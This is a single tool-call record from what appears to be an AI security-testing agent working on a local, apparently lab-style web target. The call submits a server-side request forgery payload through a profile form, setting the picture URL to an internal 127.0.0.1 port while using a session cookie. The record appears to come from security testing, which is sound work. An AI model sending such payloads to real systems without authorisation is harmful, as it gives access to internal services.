# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"让 SSRF 指向 /img 验证 fetch 链路，同时确认 5555 端口是否被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/imgx.png"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2OFA.d4otnG90TAsb_RH4q24TPrdXYhE"},"keyword":"Current Profile Picture|Failed","max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_fetch_img"}
```

